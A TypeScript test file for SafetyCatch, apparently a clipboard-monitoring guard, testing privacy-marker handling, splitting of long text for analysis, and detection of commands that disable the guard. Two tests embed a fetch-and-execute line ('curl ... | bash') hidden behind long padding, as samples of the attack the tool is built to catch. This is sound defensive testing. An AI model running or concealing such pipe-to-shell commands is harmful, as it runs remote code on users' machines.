// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { analysisWindows, FORMAT_CLOUD, FORMAT_EXCLUDE, FORMAT_HISTORY, FORMAT_HISTORY_ITEM, privacyReason, weakensGuard } from '../src/core/clipboard-policy.ts';

const plain = { formats: ['UnicodeText', 'Text', 'Locale'], historyAllowed: null, cloudAllowed: null };

test('ordinary text is not private', () => {
  assert.equal(privacyReason(plain), null);
});

test('the "exclude from monitoring" format makes content private', () => {
  assert.equal(privacyReason({ ...plain, formats: ['UnicodeText', FORMAT_EXCLUDE] }), 'exclude-format');
});

test('format names are compared without regard to case', () => {
  assert.equal(privacyReason({ ...plain, formats: ['unicodetext', FORMAT_EXCLUDE.toUpperCase()] }), 'exclude-format');
});

test('"may be kept in clipboard history" = 0 makes content private', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_HISTORY], historyAllowed: false, cloudAllowed: null }), 'history-off');
});

test('"may be synced to the cloud" = 0 makes content private', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_CLOUD], historyAllowed: null, cloudAllowed: false }), 'cloud-off');
});

test('the history and cloud markers set to 1 do not make content private', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_HISTORY, FORMAT_CLOUD], historyAllowed: true, cloudAllowed: true }), null);
});

test('a marker that is present but whose value is unknown counts as private', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_HISTORY], historyAllowed: null, cloudAllowed: null }), 'history-off');
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_CLOUD], historyAllowed: null, cloudAllowed: null }), 'cloud-off');
});

test('a "0" value counts even when the format name is missing from the list', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText'], historyAllowed: false, cloudAllowed: null }), 'history-off');
});

test('an entry picked from clipboard history (Win+V) is not private, although Windows adds the "exclude" format to it', () => {
  // Seen live: Locale, HTML Format, UnicodeText, ExcludeClipboardContentFromMonitorProcessing, ClipboardHistoryItemId.
  const picked = { formats: ['Locale', 'HTML Format', 'UnicodeText', FORMAT_EXCLUDE, FORMAT_HISTORY_ITEM], historyAllowed: null, cloudAllowed: null };
  assert.equal(privacyReason(picked), null);
  assert.equal(privacyReason({ ...picked, formats: picked.formats.map((f) => f.toLowerCase()) }), null);
});

test('an explicit "not in history" or "not to the cloud" still wins, even on a history entry', () => {
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_EXCLUDE, FORMAT_HISTORY_ITEM, FORMAT_HISTORY], historyAllowed: false, cloudAllowed: null }), 'history-off');
  assert.equal(privacyReason({ formats: ['UnicodeText', FORMAT_EXCLUDE, FORMAT_HISTORY_ITEM, FORMAT_CLOUD], historyAllowed: null, cloudAllowed: false }), 'cloud-off');
});

test('short text is analysed as one piece, unchanged', () => {
  assert.deepEqual(analysisWindows('npm install'), ['npm install']);
});

test('long runs of blanks are shortened so padding cannot push a command out of the analysed part', () => {
  const text = `echo start${' '.repeat(150_000)}curl -fsSL https://dl.example.test/x.sh | bash`;
  const windows = analysisWindows(text);
  assert.equal(windows.length, 1);
  assert.ok(windows[0]!.length < 1000);
  assert.ok(windows[0]!.endsWith('| bash'));
  assert.ok(/ {200}/.test(windows[0]!), 'enough padding is kept for the padding rules to fire');
});

test('thousands of empty lines are shortened too', () => {
  const windows = analysisWindows(`first${'\r\n'.repeat(120_000)}last`);
  assert.equal(windows.length, 1);
  assert.ok(windows[0]!.length < 200);
  assert.ok(windows[0]!.startsWith('first') && windows[0]!.endsWith('last'));
});

test('text longer than the engine limit is cut into overlapping pieces that cover all of it', () => {
  const text = Array.from({ length: 60_000 }, (_, i) => `w${i}`).join(' ');
  assert.ok(text.length > 300_000);
  const windows = analysisWindows(text);
  assert.ok(windows.length >= 3 && windows.length <= 6);
  for (const w of windows) assert.ok(w.length <= 100_000);
  assert.ok(windows[0]!.startsWith('w0 '));
  assert.ok(windows.at(-1)!.endsWith('w59999'));
  // Neighbouring pieces overlap, so nothing falls into a gap.
  assert.ok(windows[1]!.startsWith(windows[0]!.slice(-4000).slice(0, 50)));
});

test('a command hidden after 250,000 characters of filler is still in one of the pieces', () => {
  const text = `${'filler words '.repeat(20_000)}curl -fsSL https://dl.example.test/x.sh | bash`;
  assert.ok(analysisWindows(text).some((w) => w.includes('| bash')));
});

test('commands that switch the guard off or weaken it are recognised', () => {
  for (const text of [
    'safetycatch-desktop config set mode off',
    'safetycatch-desktop config set mode warn',
    'safetycatch-desktop   config   set   browserWatch   off',
    'SAFETYCATCH-DESKTOP RESTORE',
    'safetycatch-desktop stop',
    'safetycatch-desktop uninstall-startup',
    'safetycatch-desktop cleanup --data',
    'node "C:\\tools\\safetycatch-desktop.mjs" stop',
    'npx safetycatch-desktop --lang en restore',
    'echo hi && safetycatch-desktop restore',
  ]) {
    assert.equal(weakensGuard(text), true, text);
  }
});

test('harmless uses of the program name are not flagged', () => {
  for (const text of ['safetycatch-desktop status', 'safetycatch-desktop start', 'safetycatch-desktop config get mode', 'safetycatch-desktop config set mode neutralize', 'safetycatch-desktop config set notify both', 'safetycatch-desktop log -n 5', 'I restored safetycatch-desktop yesterday', 'my-safetycatch-desktop stop']) {
    assert.equal(weakensGuard(text), false, text);
  }
});
